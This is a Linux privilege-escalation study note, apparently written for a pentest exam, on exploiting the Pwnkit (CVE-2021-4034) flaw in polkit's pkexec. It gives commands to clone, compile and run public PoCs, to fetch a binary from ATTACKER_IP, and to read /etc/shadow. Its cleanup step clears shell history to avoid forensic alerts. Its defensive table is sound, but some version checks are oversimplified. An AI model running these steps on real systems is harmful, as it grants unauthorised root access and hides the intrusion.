# Polkit / Pwnkit (CVE-2021-4034)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** You have local user access to a Linux system and need to escalate privileges to `root`.
>
> **FLOW:** VERIFY `pkexec` → DOWNLOAD PoC → COMPILE → EXECUTE → ROOT SHELL
>
> **PRIMARY CHECKS:** `which pkexec`, `pkexec --version`, `apt list --installed | grep polkit`
>
> **GOAL:** Achieve immediate, reliable local privilege escalation to `root` by exploiting a memory corruption vulnerability in Polkit's `pkexec` binary, requiring no special prerequisites.

---

## 🎯 OBJECTIVE

Exploit CVE-2021-4034 ("Pwnkit"), a critical memory corruption vulnerability in Polkit's `pkexec` utility. Hidden for over a decade, this flaw allows any local user to execute arbitrary code as `root` by manipulating how `pkexec` processes `argv[0]` and environment variables, bypassing all standard authentication checks.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick vulnerability check script
echo "[+] Checking for pkexec..."
which pkexec 2>/dev/null && echo "[!] pkexec found - system is potentially vulnerable to CVE-2021-4034"

echo "[+] Checking Polkit version..."
apt list --installed 2>/dev/null | grep polkit
rpm -qa 2>/dev/null | grep polkit
```

## Manual

### Version and Service Analysis
```bash
# Check pkexec availability and version
which pkexec
pkexec --version

# Check if the polkit service is active
systemctl status polkit
ps aux | grep polkit

# Identify Linux distribution
cat /etc/os-release
```

> [!CHECK]  
> **Look for:**
> - The presence of `/usr/bin/pkexec` with the SUID bit set (`-rwsr-xr-x`).
> - Polkit versions **0.105** to **0.119** (vulnerable). Versions **0.120+** are patched.
> - If `pkexec -u root id` executes and returns `uid=0(root)`, the binary is functional and likely vulnerable.

---

# 🧭 02 — DECISION TREE

```text
                     LOCAL LINUX ACCESS ACQUIRED
                          │
                          ▼
                 Is `pkexec` present?
                 (which pkexec)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Check Version   Look for other 
              (0.105-0.119)   Privesc Vectors
                    │           │
                   YES          │
                    │           │
                    ▼           │
              Download PoC      │
              (arthepsy/berdav) │
                    │           │
                    ▼           │
              Compile Exploit   │
              (gcc cve-...c)    │
                    │           │
                    ▼           │
              Execute ./poc     │
                    │           │
                    ▼           │
              ROOT SHELL ◄──────┘
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Automated PoC Compilation & Execution

> [!WHEN]  
> The target system has `gcc` installed and internet access (or you can transfer the compiled binary).

### EXPLOIT
```bash
# 1. Download a reliable Pwnkit Proof of Concept
git clone https://github.com/arthepsy/CVE-2021-4034.git
cd CVE-2021-4034

# 2. Compile the exploit
gcc cve-2021-4034-poc.c -o poc

# 3. Execute the exploit
./poc

# Expected Result: Immediate root shell
# root@target:/home/user/CVE-2021-4034# whoami
# root
```

---

## Attack Vector 2 — Pre-Compiled Binary Transfer

> [!WHEN]  
> The target system lacks compilation tools (`gcc`) or outbound internet access.

### EXPLOIT
```bash
# 1. On ATTACKER machine: Compile for target architecture
gcc cve-2021-4034-poc.c -o pwnkit_x64

# 2. Transfer to target (e.g., via Python HTTP server or SCP)
# Attacker: python3 -m http.server 8000
# Target: wget http://ATTACKER_IP:8000/pwnkit_x64 -O /tmp/pwnkit

# 3. On TARGET machine: Make executable and run
chmod +x /tmp/pwnkit
/tmp/pwnkit
```

---

## Attack Vector 3 — Alternative PoC Implementations

> [!WHEN]  
> The primary PoC fails due to specific distribution quirks or EDR interference.

### EXPLOIT
```bash
# Alternative 1: berdav's implementation (often more stable on certain distros)
git clone https://github.com/berdav/CVE-2021-4034.git
cd CVE-2021-4034
make
./cve-2021-4034

# Alternative 2: Almorabea's implementation
git clone https://github.com/Almorabea/Polkit-exploit.git
cd Polkit-exploit
chmod +x CVE-2021-4034.sh
./CVE-2021-4034.sh
```

---

# 🧪 04 — VERIFICATION

After executing the exploit:

```bash
# Verify root context
whoami
# Expected: root

id
# Expected: uid=0(root) gid=0(root) groups=0(root)

# Verify access to restricted files
cat /root/flag.txt
cat /etc/shadow
```

> [!SUCCESS]  
> You have successfully escalated privileges to `root` and can now perform unrestricted actions on the host.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> While the exploit itself is relatively clean, leaving compiled binaries or modified permissions can trigger forensic alerts.

### Action
```bash
# 1. Remove the compiled exploit binary
rm -f /tmp/pwnkit /home/user/CVE-2021-4034/poc

# 2. Remove the cloned repository
rm -rf /home/user/CVE-2021-4034

# 3. Clear bash history
history -c
rm -f ~/.bash_history

# 4. (Optional) If you modified pkexec permissions for mitigation testing, revert them:
# sudo chmod 4755 /usr/bin/pkexec
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PWNKIT EXPLOITATION WORKFLOW
│
├── 1. Verify: `which pkexec`
├── 2. Check Version: `pkexec --version` (0.105 - 0.119 = Vulnerable)
├── 3. Acquire PoC: `git clone` or transfer pre-compiled binary
├── 4. Compile: `gcc cve-2021-4034-poc.c -o poc` (if needed)
├── 5. Execute: `./poc`
└── 6. Verify: `whoami` → `root`
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Check `pkexec` presence | `which pkexec` |
| Check Polkit version | `pkexec --version` |
| Check installed package (Debian) | `apt list --installed \| grep polkit` |
| Check installed package (RHEL) | `rpm -qa \| grep polkit` |
| Download Primary PoC | `git clone https://github.com/arthepsy/CVE-2021-4034.git` |
| Compile Exploit | `gcc cve-2021-4034-poc.c -o poc` |
| Execute Exploit | `./poc` |
| Alternative PoC | `git clone https://github.com/berdav/CVE-2021-4034.git && make && ./cve-2021-4034` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Pwnkit Execution | Auditd logs showing execution of `/usr/bin/pkexec` by non-root users | **Patch Immediately:** Update `polkit` to version 0.120 or later. |
| Exploit Compilation | Execution of `gcc` or `make` by standard users in `/tmp` or home directories | Restrict compilation tools to administrative accounts; monitor for suspicious build activity. |
| Binary Transfer | `wget` or `curl` downloading unknown executables to `/tmp` | Implement egress filtering; use application allowlisting (e.g., AppArmor, SELinux). |
| Temporary Mitigation | N/A | Remove the SUID bit: `chmod 0755 /usr/bin/pkexec` (breaks some functionality but stops exploit). |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Pwnkit is the ultimate "silver bullet" for Linux local privilege escalation.** Unlike complex kernel exploits that may panic the system, Pwnkit is highly reliable, requires zero preconditions (no specific group memberships or sudo rights), and works across almost all major Linux distributions. The vulnerability stems from a fundamental flaw in how `pkexec` handles `argv[0]` when no arguments are passed, leading to an out-of-bounds memory write. Always check for `pkexec` first; if it's there and unpatched, root is seconds away.

> [!TLDR]  
> **1. `which pkexec` → 2. Clone PoC → 3. `gcc` compile → 4. `./poc` → 5. Root.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

